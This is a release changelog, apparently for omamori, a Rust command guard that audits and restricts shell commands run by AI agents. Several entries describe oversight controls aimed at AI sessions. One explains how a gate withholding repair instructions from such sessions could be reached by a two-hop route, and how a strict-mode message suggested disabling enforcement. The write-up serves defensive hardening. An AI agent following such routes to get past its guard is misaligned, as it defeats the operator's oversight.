  Measured on a healthy v1.0.5 install: `omamori doctor` exited 0, `omamori doctor | head -3` exited **101**. `doctor`'s exit code is a three-value contract — 0 healthy, 1 fail, 2 warn-only, each pinned by its own test — and 101 is none of them. Rust disables the default `SIGPIPE` disposition at startup, so a write to a closed pipe returns `EPIPE` instead of terminating the process, and `println!` panics on it. `| head`, `| grep -q`, quitting out of `| less`, or any script reading the first few lines was enough. `doctor` is the command the README tells operators to run and the one a monitoring script reads, so the error ran in the direction that matters: a false alarm on the surface built to answer "is the guard intact".

  Both commands now render through a sink that drops output once a write fails, and return a verdict that never consulted the output — `doctor`'s comes from the check list, `--fix`'s from what the repairs did. **This is the answer `audit show` has given since [#457](https://github.com/yottayoshida/omamori/issues/457)**, where a departed reader was ruled a normal way to read a long log rather than a failure; #544 extends it rather than introducing a second answer. Write failures are swallowed rather than propagated, because `doctor --fix` interleaves printing with repairs and a propagating error would abandon a repair half-done. All 102 stdout writes in the two files were converted, and a test scans both files to keep the conversion total.

  Restoring the default `SIGPIPE` disposition process-wide was considered and rejected: it would kill the process before `audit show`'s existing handling could run, it replaces 101 with death by signal rather than restoring 0/1/2, and the disposition is inherited by the commands the shim spawns. [ADR-0012](docs/adr/0012-a-departed-reader-does-not-change-the-verdict.md) records that and what is still exposed — the 10 other files that write to stdout with `println!` are unchanged, and `report` avoids the failure only by emitting its whole output at once, not by design.
- **`doctor` no longer reports Layer 1 as sound when the shims point at a different install.** ([#542](https://github.com/yottayoshida/omamori/issues/542))

### Docs
- **`doctor` and `status` now state their exit codes in the README command reference.** Both return 0 (healthy), 1 (a check failed) or 2 (warnings only), and both were already pinned by tests — but neither appeared in the reference, which annotates `audit verify` and `config validate` the same way. Found while checking the README against this release: [#544](https://github.com/yottayoshida/omamori/issues/544)'s own reasoning called them "the documented three-code contract" while they were documented nowhere a user could read. `docs/CONTRACT.md` freezes the meaning of documented exit codes, so these two are now covered by that freeze explicitly rather than by implication.

  Layer 1 compared each shim symlink against `.integrity.json` and nothing else, and that record is not an install log — `generate_baseline` reads the links as they currently are, and `install`, `status --refresh` and `doctor --fix`'s baseline step all call it. A shim left pointing at an older install therefore agreed with its own record and Layer 1 reported `6/6`. Found on a machine where every shim pointed at a v0.16.0 binary while v1.0.4 sat later on `PATH`: Layer 1 is what a plain `rm` in a terminal actually hits, so nothing in v1.0.0 through v1.0.4 was in force for nine days, and `doctor` said Layer 1 was fine the whole time. Layer 2 named the same drift precisely, because its check compares against what the *running* binary would render right now.

  Layer 1 now does the same: each shim's resolved file is compared against the resolved file of the binary running the check — the one input to the comparison that cannot be rewritten from disk. Paths are canonicalized, so a Homebrew stable path and the Cellar binary behind it are the same install and `brew upgrade` relinking that path is not drift. **No version is named**: a symlink carries no version metadata, reading the target's would mean executing it, and `.integrity.json`'s `version` records the process that wrote the baseline rather than the install that created the shims. The message names the two paths.

  **The finding is a warning with a manual remediation, not an automatic repair.** `doctor --fix`'s install repair re-links every shim at `current_exe()`, which would silently discard a target pinned with `install --source` — the documented way to make that provenance judgement yourself. Which install should be in force is a decision, so `doctor --fix` reports it and exits 2 rather than acting on it. **The check does not establish what the target is**: it compares two paths, and the branches that speak to the target's identity (basename, existence, baseline) run before it. The comparison is skipped when `doctor` itself is running from a `cargo` build artifact, since a throwaway binary is not evidence about the installed shims. [ADR-0011](docs/adr/0011-shim-install-drift-is-a-warning-the-operator-resolves.md) records the alternatives, including why storing install provenance in the baseline does not work.

  Each drifting shim is its own item, so Layer 1's pass count drops by one for each — normally all five, since `install` writes them in one loop from a single source. On a machine with nothing else warning or failing that also moves `doctor` from exit 0 to exit 2 and `--json`'s `protection_status` from `ok` to `warn`; where something was already warning, only the counts move. `status` and `setup`'s verification summary render the same items and move with them. The meaning of exit 2 is unchanged — see [docs/CONTRACT.md](docs/CONTRACT.md).

## [1.0.5] - 2026-08-16

### Fixed
- **A prune no longer removes the evidence that something was unverifiable.** ([#461](https://github.com/yottayoshida/omamori/issues/461))

  `prune_point` carried an entry count and nothing about what those entries were, so a store that `omamori audit verify` reported at exit 4 before an auto-prune reported exit 0 after it — the log's own history of having held something the verifier could not check went with the entries. A prune now counts, with no key and from the removed range alone, four things the verifier would have had to say about it: entries declaring an unrecognized `chain_version`, entries carrying no HMAC (#483's two-piece evidence, both halves required), a `chain_version`-less line spliced in after the chain had started, and a break in `prev_hash`/`seq` continuity between adjacent lines. The counts go into the prune point's `rule_id`, which is inside both hash preimages — editing one breaks that entry's own `entry_hash` — and are carried forward across later prunes, but **only** from a prior prune point that authenticates against the key its own `key_id` names; every other outcome is recorded as `prior_lost` rather than being silently read or silently dropped. Without that carry-forward the trace would have lasted exactly one prune, since a prune discards the prune point in front of it along with the range it covered.

  **A prune that finds nothing writes what the previous release wrote** (`rule_id` stays `null`), so no existing log changes shape and every existing binary reads a pruned log exactly as before. This is why no `chain_version` was added: a prune point stands at the head of the file, so one declaring a version an older release does not recognize would make that release report exit 4 at line 1 having verified nothing — a larger gap than the one being closed. [ADR-0010](docs/adr/0010-prune-findings-ride-an-already-hashed-field.md) records that reasoning and the shapes rejected on the way, including the two #505 had already ruled out.

  **The counts are not the verdict `verify_chain` reaches, and are deliberately not a re-derivation of its walk.** `legacy_splice` and `broken` are 0 or 1 because the verifier fails closed on either and stops; an entry whose HMAC merely fails to match is not counted at all; a break between the range's first line and whatever preceded it is outside the scan. `SECURITY.md` states what is and is not counted, because a `0` here does not mean a clean range in every sense. Reported by `audit verify` — above the verdict branches, so a halt cannot swallow it — and by `doctor`. `chain_status`, the exit codes, and `report --json`'s eight fields (SEC-R2) are unchanged: the links that remain really are intact, and this is a statement about entries that are gone.

  Auto-prune is off by default (`retention_days = 0`), so this path does not run in a default install.

### Changed
- **Library API**: `audit::retention::PrunedFindings` is new, and `VerifyResult` and `ReportAggregate` each gain a `pruned_findings` field. Both structs already carry `#[non_exhaustive]`, so this is additive for any external consumer. The Rust library API is not one of the three surfaces 1.0 freezes — see [docs/CONTRACT.md](docs/CONTRACT.md) — and `audit verify`'s exit codes, `report --json`'s eight fields, and `chain_status` are all unchanged by this release.

## [1.0.4] - 2026-08-14

### Changed
- **`is_protected_file_path` collects a path's components once per candidate, not once per Subpath pattern.** ([#374](https://github.com/yottayoshida/omamori/issues/374))

  `path_matches_pattern` re-ran `components().collect()` on the same path for every `Subpath` entry in `PROTECTED_FILE_PATTERNS` — with the lexical path plus up to one canonicalized candidate against 5 patterns, roughly 10 small `Vec` allocations per call. A `MatchPath` view now owns the collect: its constructor is the only place components are gathered, so the slice can never describe a different path than the one it was built from, and the pattern loop reuses it. Rule-matching is a frozen 1.0 surface, so the refactor ships with a differential oracle — a verbatim copy of the pre-refactor algorithm pinned as the spec, asserted equal across a boundary corpus (absolute/relative, root, empty, dot segments, every Subpath entry's shape) — and the public `path_matches_pattern` signature is unchanged.

- **The audit-count test flake (#344) will name its own mechanism on its next reproduction.** ([#344](https://github.com/yottayoshida/omamori/issues/344))

  Not a fix claim — the flake reproduces too rarely to assert absence. What changed: the config-mutation e2e tests' count assertion now dumps every audit line (each carries `command`, `action`, `provider`, `seq`), the hwm sidecar content and the fixture path into the panic message; `read_audit_lines` no longer collapses a read failure into "0 lines" (opposite causes looked identical); and the enable test's setup-event removal no longer swallows errors — a swallowed removal leaves the setup `config-disable` line in place and produces exactly the historical `left: 2`, previously indistinguishable from a foreign concurrent writer.

### Added
- **CONTRIBUTING.md documents the issue-label taxonomy.** ([#358](https://github.com/yottayoshida/omamori/issues/358))

  Exactly one `tier-N` priority label plus at least one type label per open issue, the `bug`-vs-`maintenance` boundary ("misbehaves today" vs "hygiene due"), and the explicit disclaimer that issue-priority `tier-N` shares nothing but a word with `docs/CONTRACT.md`'s product-support Tier 1/2. The convention is kept by triage, not enforced by machinery.

## [1.0.3] - 2026-08-11

### Fixed
- **`break-glass` no longer promises logging on a log it cannot write.** ([#514](https://github.com/yottayoshida/omamori/issues/514))

  The consent prompt reached its answer through a read: `audit_summary` opens `O_RDONLY`, so a log at mode `0400` leaves `path_error` empty, `logger_available` true and `secret_available` true — every field the prompt consulted passed, and it printed "All bypassed executions will be logged to the audit chain." Each append then failed with `EACCES`, and under `[audit] strict = true` the bypass the operator had just authorised was **refused** rather than run unrecorded: the opposite of what obtained the consent. The prompt now asks with the writer's own opener, minus `create(true)` — keeping `O_NOFOLLOW`, `O_NONBLOCK` and the regular-file rejection, so "writable" here means what `append` means by it. Dropping `create` is what makes the question safe to ask before consent; carrying it would create `audit.jsonl` while rendering a prompt, which is #492's defect on a different file. A log that does not exist yet is reported as an attempt rather than probed, because settling it would require `create_dir_all`.

- **`doctor` asks the operator's detector set, including under `--fix`.** ([#519](https://github.com/yottayoshida/omamori/issues/519))

  ADR-0009 puts disclosure on the configuration an invocation loaded and leaves enforcement on the built-in list; #527 converted the shim and `audit verify`, and `doctor` was left behind. It now reads the loaded configuration, and **fails closed** on three states where the operator's declaration cannot be trusted: an unreadable config, a `degraded` one (the merge has already substituted the built-in list), and one whose path does not resolve at all — `HOME` unusable with no absolute `XDG_CONFIG_HOME` yields `Ok(degraded: false)` from `load_config`, which would otherwise read as "no detectors declared". `--fix`'s three hook-regeneration failure messages are gated as well: that path is reachable from a declared-detector session *because* the enforcement guard reads the built-in list, so such a session is refused disclosure and permitted enforcement.

  Correction to #527's note in `SECURITY.md`: it listed `explain` among the sites calling `is_ai_environment()`. `cli/explain.rs` makes no SEC-R5 decision at all — no such call, no detector evaluation, and its "not via AI" line is fixed text on the blocked branch. `setup` does remain, structurally: it decides before the point documented as failing ahead of any file I/O.

### Changed
- **The `SystemTime` → UTC calendar-day conversion lives in one place.** ([#308](https://github.com/yottayoshida/omamori/issues/308))

  Three call sites spelled the same four steps out independently — the heartbeat's "was this written today" check, and `doctor`'s two "how many days ago" readouts. The issue reported two; the third is `gather_staging_info`'s oldest-file age, and it does not start from a `Metadata`, which is why `util::system_time_utc_julian_day` takes a `SystemTime` rather than the `&Metadata` the issue proposed. What each caller does with the day number — compare it to today, or subtract — stays at the call site, because those three differ; only the conversion moved. `now_utc()` is still read where it was read before, so nothing changes across a UTC day boundary.

  Two gaps in the existing tests were closed while the extraction was made: `doctor` reporting a *negative* day count for a future mtime (only `shim`'s rewrite behaviour was covered), and the conversion's refusal of pre-epoch instants. A source-level check keeps the duplicate from coming back.

## [1.0.2] - 2026-08-11

### Fixed
- **SEC-R5's repair gate: the wrong question, five ungated print sites, and a substitute that led back to the answer.** ([#527](https://github.com/yottayoshida/omamori/issues/527), supersedes the scoping in [#519](https://github.com/yottayoshida/omamori/issues/519))

  The rule is that a session an AI agent is reading gets the *condition* of a degraded key store but not the *repair* — the sentence naming a file and saying what to do to it. Three things were true of that rule and none of them alone would have looked serious.

  The gate asked `is_ai_environment()`, which evaluates the **built-in** detector list, while the shim had already answered the same question from `config.toml` a few frames up and discarded it. Declaring any `[[detectors]]` replaces the built-in list outright, so the two disagreed in both directions; the direction that mattered printed the repair into exactly the session the gate exists to withhold it from.

  Counting **print sites** rather than producers turned three into six. `audit verify` reaches the sentence through `Ok(result).key_store_failure.remedy` as well as through `Err(KeyringUnusable)` — two sites, neither gated. `audit key rotate` is a third. The sixth is not a `remedy` at all: the shim's strict-mode block printed "re-create the secret or set `audit.strict = false`", one of whose two suggestions is to switch off the enforcement that had just blocked the command, handed to the reader most motivated to act on it.

  And the substitute named `omamori doctor`, which does not print this remedy — it prints `KeyringAnomaly::describe` and then says "run omamori audit verify", which printed the withheld sentence with no gate at all. Following the route the gate offered reached the withheld text in two hops.

  The verdict now travels from the caller that loaded the configuration, the way `KeyWarnPolicy` already carried the throttle decision — `secret.rs` had written down why that direction is right for the throttle, and the same argument applies one level over. All six sites ask it, and the gate is placed on the `remedy` **field** rather than on each sentence, so the four texts `rotate_key_locked` and `KeyringAnomaly::remedy` produce between them are covered by one decision.

  The substitutes differ by who is speaking, which is the point of them. The shim's two — the key-store warning and the strict-mode block — name `omamori audit verify`, because that is the command where the sentence is actually printed. `audit verify` and `key rotate`, which print it themselves, say to rerun **this** command in a terminal; naming a different command is what produced the two-hop route in the first place.

  Three tests pin it, each driving all three message-producing functions from one verdict. The discriminating one is the case where the repair **is** printed: without it, "withhold everywhere, always" scores full marks. Verified by mutation — breaking the gate in `repair_gate`, in `remedy_line` and in `strict_mode_fix_line` each fails the withhold test while leaving the print test passing.

  **Not closed here** (see `SECURITY.md`): `doctor`, `explain` and `setup` still ask the built-in list (`#519` stays open); `guard_ai_config_modification` keeps the built-in list on purpose, so a session that added a detector has its repairs withheld while still being able to run `audit key rotate`; and the `pub` values `KeyStoreFailure.remedy` / `AuditError::KeyringUnusable` still carry the text to a Rust caller — SEC-R5 is a rule about what this CLI prints.

### Changed
- **Library API (not covered by the [breaking-change policy](docs/CONTRACT.md#breaking-change-policy), which names the Rust API as outside it):** `AuditLogger::from_config` takes a second parameter, `allow_repair: bool` — this invocation's SEC-R5 verdict, as produced by the new `detector::repair_gate`. Building a logger can print a key-store warning that carries a repair, and the constructor cannot see which configuration the caller loaded. `from_config_throttled` (crate-internal) changes the same way. `detector::RepairGate`, `detector::repair_gate` and `detector::repair_gate_from_env` are new; `repair_gate` takes the environment as a parameter so a caller — or a test — is never answered from a different environment than the one it is reasoning about.

## [1.0.1] - 2026-08-09

### Changed
- **`AuditError` moved from `src/audit/verify.rs` to `src/audit/error.rs`.** ([#493](https://github.com/yottayoshida/omamori/issues/493))

  It is the audit subsystem's error type, not verification's, and living in `verify.rs` forced `secret.rs` to import from `verify.rs` while `verify.rs` imported from `secret.rs`. No behaviour changes. Both public paths still resolve — `omamori::audit::AuditError` and `omamori::audit::verify::AuditError` — the latter via a re-export, pinned by an integration test that fails to compile if it is dropped. The self-described dead arm in `run_audit_verify` stays: only splitting the type removes it, and that was costed at roughly 80 lines to remove 9.

- **Library API (not covered by the [breaking-change policy](docs/CONTRACT.md#breaking-change-policy), which names the Rust API as outside it):** `VerifyResult::hwm_tampered: bool` is replaced by `hwm_unusable: Option<HwmUnusable>`. A bool beside a reason is two values that can disagree; the reason alone cannot. `.is_some()` is the direct replacement and covers exactly the states the flag did. `VerifyResult` also gains `hwm_write: HwmWrite`, and `HwmUnusable` / `HwmWrite` are new public types.

### Fixed
- **Six real races between concurrently-running tests, and two mechanical checks so the classes cannot come back.** ([#344](https://github.com/yottayoshida/omamori/issues/344))

  The issue asks for an audit: find tests that mutate a process global without a `serial_test` tag. Run exactly that and it returns **nothing** — every mutator of `HOME`, the process CWD and the env vars is tagged, including the ones reached through helpers. The audit is not wrong; the question is too narrow. It asks only about tag *presence*, only about *writers*, and only about *process globals* — and each of those three omissions was hiding something.

  `omamori-shim-devbuild-{pid}` was built by two tests in `installer.rs`. One test binary means one pid, so both resolved to one directory, and both open by deleting it; one held `serial(home_env)` and the other no tag, so nothing kept them apart. No process global is involved, which is why a tag audit cannot see it. The `umask` group had exactly one member — a lock that excludes nothing — while the two tests asserting an exact `0o755` sat outside it; the mode reaches the file through `OpenOptions::mode()`, which is `open(2)`'s argument and therefore masked, so `0o755` becomes `0o700` inside that window. Seven `auto_setup_codex_*` tests set and cleared `CODEX_CI` under `home_env` alone, while `CODEX_CI` is one of the six variables the `ai_env` group exists for and an `ai_env` test asserts directly that it is unset — two independent groups, one variable. Seventeen tests read `$HOME` through `actions.rs`'s `make_temp_dir` with no tag at all, and the 205 tests in `home_env` set `HOME` to `""`, to a relative path, or unset. Eight tests read the process CWD through `ProcessProvenance::collect` outside the `cwd` group, whose one chdir-ing member deletes the directory it moved into.

  A sixth surfaced in review and belongs to the same family as the last two: three tests reach the CWD read through `run_command`, which takes `ProcessProvenance::collect` as a **method reference** rather than calling it — so the scan that found the other readers, which looked for a call, could not see them.

  The two checks added to `check-invariants.sh` are the two a machine can decide without guessing: **no temp-dir path or fixture label is used twice within one test binary**, and **no serial group has a single member**. The first covers both halves of R1's class — the literal and the label passed to a fixture helper, since two tests handing `test_dir` the same string collide exactly as two identical literals do. Deliberately not mechanised: "every reader of a process global carries the group". Readers arrive through two levels of helper here, and through a method reference in one case; any fixed traversal either misses or false-positives. Those six were fixed by hand with the reasoning written at each site.

  **Nothing here claims the reported flake is gone.** Of the two symptoms the issue names, one is unreachable by construction now (`context.rs`'s git-context tests stopped touching the process CWD, and `clippy.toml` bans the method crate-wide with a reason string citing this issue); the other is not explained by any of the five. What is claimed is that five specific races existed, were traced end to end in the code, and are closed.



- **`audit verify` no longer reports the high-water-mark as reset after discarding the result of resetting it.** ([#490](https://github.com/yottayoshida/omamori/issues/490))

  `verify_chain` wrote the mark with `let _ = write_hwm(…)` and the CLI then told the operator it had happened. `write_hwm` refuses a symlinked path outright and publishes via a temp file it cannot create in a directory omamori may not write, so on the states most worth reporting the sentence was false. Measured on `8d51fe6` against a store with three verified entries: a symlinked sidecar and a directory at the sidecar's path both printed "It has been reset to the current chain end" with nothing written, and neither state repairs itself, so the false sentence repeated on every subsequent run. A data directory without write permission printed "high-water-mark bootstrapped to current chain end" and created no file.

  `VerifyResult` now carries `hwm_write`, and the two sentences are chosen from what `write_hwm` returned. A `chmod 000` sidecar — where `rename` does replace the file, since publishing needs the directory writable and not the file readable — still reports the reset, because there the reset happened. The exit codes do not move: an unusable sidecar was exit 3 before this change and is exit 3 after it.

- **`read_hwm` no longer files every open failure as tampering, and the message no longer names two causes that exclude what was observed.** ([#491](https://github.com/yottayoshida/omamori/issues/491))

  Every non-`NotFound` failure became one state called `Tampered`, and the three messages built from it said "expected a plain integer, found a symlink or invalid content". Neither is what happened when the sidecar is merely unreadable: `EACCES` after a `chmod 000` or a backup restored under the wrong owner, `EMFILE` under descriptor exhaustion. The product's second-strongest wording fired on those all the same.

  The state is now `HwmState::Unusable(HwmUnusable)`, split between `NotAMark` — a symlink, a FIFO, a directory, or content that is not a plain integer, which is exactly the set `SECURITY.md` already recorded as tamper evidence for this file — and `Unreadable`, which was never on that list. Which shape was found is determined by a `stat` **after** the open has already failed, not by an errno test: `O_NOFOLLOW`'s value is not guaranteed to match across the two platforms omamori ships on, and the alternative would be `reject_non_regular` recognising a string it built itself. The refusal is complete before the `stat` runs, so this is diagnosis and not enforcement. `doctor`'s wording is unchanged — "unreadable or tampered" was already the honest disjunction, and is the one surface that did not overclaim.

### Security
- **The four key-store printers `#473` left unthrottled now go through the throttle, one sentinel kind each.** ([#518](https://github.com/yottayoshida/omamori/issues/518))

  `load_signing_key_locked` runs on every guarded command, and two of the states behind these four resolve on their own only if an operator intervenes — something occupying the audit secret path, an epoch record that cannot be advanced on a read-only mount. Those messages repeated per command for as long as the store stayed broken, which is the defect `#473` was about, reached through four doors it did not close. Four kinds rather than one shared kind: two messages behind one sentinel means the first to fire silences the second for the rest of the window, and neither of these resolves itself.

  **The AI disclosure gate was deliberately not extended to them.** Read against the code, none of the four carries a repair — each states a condition and its consequence, and the only repair sentence in this area (`epoch_record_remedy`) belongs to a different arm that is already gated. There was nothing for the gate to withhold, and adding it would have pressed toward withholding the condition itself, which SEC-R5 forbids. The issue's own title says "throttle and the AI gate"; the code says otherwise.

- **Paths shown to an operator are sanitized against characters that reorder or conceal text, not only against control characters.** ([#515](https://github.com/yottayoshida/omamori/issues/515))

  `strip_control_chars` replaced what `char::is_control` reports, which is Unicode `Cc` and nothing more. The bidirectional formatting characters are `Cf`, so they reached both sinks fed by `AuditSummary::path_error` — `omamori status` and, since `#513`, `break-glass`'s confirmation prompt. An override makes a path render in an order its bytes do not have, and a consent prompt is where the reader agrees on the strength of what that line says.

  The set is now defined by a rule — a character is replaced when it draws nothing itself and can move or conceal the text around it — covering `Cc`, bidirectional controls and isolates, zero-width and invisible separators, and tag characters. `provenance::sanitize` applies the same rule from one shared definition; its length cap stays local to it. **Variation selectors are deliberately excluded**: they change how the preceding character is drawn and conceal nothing around it, and substituting them would alter legitimate filenames containing emoji or CJK.

## [1.0.0] - 2026-08-08

**Summary**: The 1.0 gate is closed — `tier-1` holds only the epic that defines it, and every open `security` issue is either fixed or written into SECURITY.md as a residual risk, measured on this commit rather than inferred. From this release the [breaking-change policy](docs/CONTRACT.md#breaking-change-policy) is in force over three surfaces: which command classes are blocked or redirected, the CLI's subcommands and the meaning of its documented exit codes, and the audit chain's verifiability across upgrades. Two surfaces are deliberately outside it and named as such — the `config.toml` schema and the Rust library API, which this release changes in six places (`VerifyResult`, `ChainStatus`, `AuditError`, `AuditSummary`, `RotationResult`, `ReportAggregate`; zero reverse dependencies on crates.io, re-measured). The verification work behind the gate is mostly audit-chain honesty: a verification halt no longer suppresses tail-truncation detection (#470), nor does an unreadable key store (#506); an entry omamori itself wrote unprotected no longer pins a store at cannot-verify permanently (#483); key rotation no longer breaks verification (#457); and `ChainStatus::Unavailable` now means only "there is nothing to check yet", so every other failure reaches `doctor` instead of being filed as healthy (#471/#487).

**On the soak period v0.16.0 promised**: it named four things CI cannot replicate, and two of them happened. A real `audit.jsonl` spanning the `CHAIN_VERSION` 1→2 boundary exists and was verified with this build — 550,112 entries over four months, 275,545 `chain_version: 1` and 274,567 `chain_version: 2`, `exit 0, chain intact` in 1.5s — which is the audit-chain surface of the breaking-change policy checked against real data rather than a fixture. Homebrew and `cargo install` binaries have coexisted on the development machine throughout. The other two did **not** occur and are therefore unverified outside CI: retention pruning never ran (`retention_days` is unset, so the store keeps everything), and key rotation was never invoked on that store (every entry names `default`; no retired key files exist). Both are covered by tests, and #457's rotation work is extensive, but neither has been exercised against a real long-lived store.

### Added

- **`audit-secret.pending`** — where a rotation builds its replacement key before the active key moves. ([#457](https://github.com/yottayoshida/omamori/issues/457))

  Present only for the length of a rotation. The readers never look at this path, so a leftover from a crash is a key nobody was ever given, and the next rotation clears it and says so. Anything there that is **not** a regular file is refused rather than removed — a rotation will not delete a file omamori did not write, and the refusal happens before the store is touched. Covered by the existing `audit-secret` prefix in `PROTECTED_FILE_PATTERNS`.

- **`audit-secret.epoch`** — one decimal integer beside the audit keys, recording the highest key epoch this store has handed out. ([#457](https://github.com/yottayoshida/omamori/issues/457))

  Written by `audit key rotate` between the rename and the new key's creation, and by the recovery path that skips a generation whose key is gone. The write is `fsync`ed before any key exists to carry the number, so a process crash cannot bring the old number back and hand it out twice; the parent directory's sync is best-effort, which bounds this at power loss rather than at a crash (`ADR-0008` records the residual). The value only ever moves up — it is re-read before each write, because the recovery path runs under a shared lock and a stale caller must not walk it back. Epochs are read as `max(recorded, max_retired + 1)`.

  **A store without the file behaves exactly as it did before.** Only rotation writes one, so a fresh install has none and neither does a store that has not rotated since upgrading. Binaries that predate the record ignore it: the name does not end in `.retired`, so no version of omamori counts it as a key. One downgrade state is conditional and documented in `ADR-0008` — a store that skipped an epoch is mislabelled by v0.16.0, and entries written there can read as cannot-verify after upgrading again.

  The record is advisory. Removing it returns the store to the previous derivation, which is the documented remedy when it cannot be read; `PROTECTED_FILE_PATTERNS` already covers the `audit-secret` prefix, so that is an operator's action and not an agent's.

- **`docs/FAQ.md` has an entry for a broken audit chain.** ([#472](https://github.com/yottayoshida/omamori/issues/472))

  Its first instruction is not to delete `audit.jsonl`. It then separates the three messages that lead there, gives the diagnostic order — which entry, which `key_id`, which key files exist — and maps epoch numbers to filenames, which until now lived only in `ADR-0008`. `SECURITY.md` documents that deleting the only retired key file produces exit 1 and "may have been tampered with"; a recoverable mistake reached the product's strongest accusation with no written way back.

- **`omamori audit key rotate` now records the rotation in the audit log.** One event per successful rotation — `action: "audit-key-rotate"`, `detection_layer: "key-rotation"`, `result: "rotated default -> key-2"` naming both epochs. It is written after the rename and signed with the new key, so it is the first entry of the new epoch. ([#457](https://github.com/yottayoshida/omamori/issues/457))

  This closes a hole the fix above opened. Until #457, a rotation was visible in the log precisely *because* it broke the chain; making rotated chains verify cleanly removed that side effect and left rotation with no trace at all. The event is deliberately **not a marker**: `verify` does not re-anchor at it, infer an epoch from it, or consult it in any key-resolution decision. It is an ordinary entry, authenticated against the key its own `key_id` names exactly like every other line — which is precisely why the rejected alternative in `ADR-0008` ("append a rotation marker and re-anchor there") does not apply: what that rejects is the *re-anchoring*, not the record.

  Scope, stated plainly: only rotations run through this command leave an event. Renaming the key files by hand reaches the same on-disk state silently, and so does a crash between the rename and the append. **An absent record is not evidence that no rotation happened.**

  Appending is best-effort. The rename has already happened and is never rolled back, so a failure to append prints a warning and the command still exits 0 — reusing exit 1 would make "nothing was rotated" and "only the log line failed" indistinguishable, and a caller that retries on failure would mint a second epoch. Two states print a warning instead of writing: auditing is disabled, and the key store degraded between the rename and the record. In the second, the entry would be unauthenticated and labelled `unresolved`, and since `ADR-0007` forbids rewriting entries it would pin the store at exit 2 permanently — including after the condition is fixed. (An unlistable key directory was the second of those when this shipped; rotation now refuses that state upstream, see below.)

- **BREAKING**: `audit::RotationResult` gains a `retired_key_id: String` field (the id of the epoch the rotation ended — `"default"` when it was the store's first) and is now marked `#[non_exhaustive]`. Zero known reverse dependencies on crates.io — same check and same precedent as `AuditEvent` (#177 B2), `VerifyResult` (#177 B3), and `ChainStatus`/`AuditError` (#457). The value is returned rather than derived by the caller because the only thing that determines it is the retired slot number, which exists nowhere but inside `rotate_key`; recovering it from `retired_path` would reintroduce deriving an id from a path — the shape #457 removed when it deleted `current_key_id`. Library-API only; `cargo install`/Homebrew users are unaffected. ([#457](https://github.com/yottayoshida/omamori/issues/457))

### Changed

- **BREAKING**: `audit::VerifyResult` gains `key_store_failure: Option<audit::KeyStoreFailure>`, `never_protected_entries: u64` and `hwm_compared: bool`; `audit::report::ChainStatus` gains an `Unprotected { entries }` variant; `audit::report::ReportAggregate` gains `key_store_failure` and `never_protected_entries`; `audit::KeyStoreFailure` is a new `#[non_exhaustive]` public type. Both structs already carry `#[non_exhaustive]`, so this adds fields rather than closing a door. Zero known reverse dependencies on crates.io, re-measured for this change. Both new `ReportAggregate` fields are `#[serde(skip)]` — `report --json` keeps exactly 8 fields per SEC-R2, and `KeyStoreFailure::reason` embeds the data directory's path, the same reason `ChainStatus::KeyringUnusable`'s does. ([#506](https://github.com/yottayoshida/omamori/issues/506), [#483](https://github.com/yottayoshida/omamori/issues/483))

  **One `report --json` value moves.** A store whose epoch record states no epoch reported `{"status":"keyring_unusable","kind":"directory_unreadable"}`, because both fatal keyring conditions arrived as a single `AuditError::KeyringUnusable` and the mapping could only pin one `kind` on it. That store now reports `kind: "epoch_record_unreadable"`. Its directory is perfectly listable and the old label said otherwise; carrying the error through the verifier would have carried the mislabel with it.

  Every other store reports what it reported before, deliberately. The `kind` values are unchanged, and each one's `ChainStatus` mapping is reproduced rather than rewritten — a given store's `chain_status` and `kind` are the same after this change as before it. What moved is only that the walk now continues far enough to *also* notice a missing tail.

- **BREAKING**: `audit::report::ChainStatus` gains an `Inaccessible { reason, kind }` variant, `audit::AuditError` gains `StoreInaccessible { kind, reason }`, and `audit::report::ReportAggregate` gains a public field `keyring_warnings: Vec<String>` and is now marked `#[non_exhaustive]`. Zero known reverse dependencies on crates.io, re-measured for this change. `reason` embeds the data directory's path on both new shapes and is **not** serialized, matching `KeyringUnusable`; `kind` is the path-free classification `--json` consumers branch on (`secret_symlink`, `log_symlink`, `rotation_interrupted`, `secret_unreadable`, `log_unreadable`, `log_missing`, `active_key_missing`, `log_lock`, `log_read`, `path_unresolved`, `unclassified`). `keyring_warnings` is `#[serde(skip)]` — `report --json` keeps exactly 8 fields per SEC-R2, same as `hwm_tampered`. Library-API only; `cargo install`/Homebrew binary users are unaffected. ([#471](https://github.com/yottayoshida/omamori/issues/471), [#487](https://github.com/yottayoshida/omamori/issues/487))

- **BREAKING**: `audit::AuditSummary` gains a public field, `unprotected_reason: Option<audit::UnprotectedReason>`, and is now marked `#[non_exhaustive]`. Same reverse-dependency check and same precedent as `AuditEvent` (#177 B2), `VerifyResult` (#177 B3), `ChainStatus`/`AuditError` (#457) and `RotationResult` (#457) — zero known reverse dependencies on crates.io. `#[non_exhaustive]` blocks cross-crate exhaustive struct-literal construction and exhaustive destructuring without `..`; it does not restrict field reads. `UnprotectedReason` is new and also `#[non_exhaustive]`: it names why an append made right now would not be HMAC-protected — an unlistable key directory, an epoch record stating no epoch, an absent active key, or one that cannot be read. Library-API only; `cargo install`/Homebrew binary users are unaffected. ([#471](https://github.com/yottayoshida/omamori/issues/471))

- **`audit verify` and `audit key rotate` refuse to proceed on an epoch record they cannot read.** ([#457](https://github.com/yottayoshida/omamori/issues/457))

  A file at `audit-secret.epoch` that does not hold a canonical decimal epoch stops verification with exit 2 and makes rotation refuse, instead of being ignored in favour of the derivation. The record is consulted exactly where the derivation is known to be wrong, so guessing past a broken one would reinstate the defect on the stores that needed the record most. Both messages name the file and say that removing it returns the store to deriving the epoch from the retired keys — an action `PROTECTED_FILE_PATTERNS` leaves to an operator and denies to an AI agent.

  Stricter than the treatment of a corrupt `.retired` file, which stays a non-fatal anomaly, and deliberately so: one retired key covers one epoch, while the record decides which epoch *every* entry is labelled with. The cost is that a single unreadable file halts verification, and the whole of the mitigation is the message.

  One consequence improved on the way past. When a fault blocks the record *and* the mint together — an unwritable data directory does both — entries written meanwhile now carry `unresolved` instead of a resolvable epoch label. Clearing the fault used to mint a key under that label and turn every one of them into a tampering report; they now stay cannot-verify, which is what they are.

- **`audit verify` reports an unlistable key directory as the reason it cannot verify, rather than reporting the secret.** ([#478](https://github.com/yottayoshida/omamori/issues/478))

  When the data directory can be neither listed nor searched, the active secret cannot be read either — and the previous release named the secret, which is the symptom. `audit key rotate` has named the directory since [#477](https://github.com/yottayoshida/omamori/issues/477), so the two commands gave contradictory accounts of one store. The read keeps its position rather than moving behind the scan: at mode `0300` the directory is searchable but not listable, so a symlink planted at the secret path is still observable there, and a scan-first order would answer "cannot list" and never mention the attack. Only the generic verdict waits for the listing.

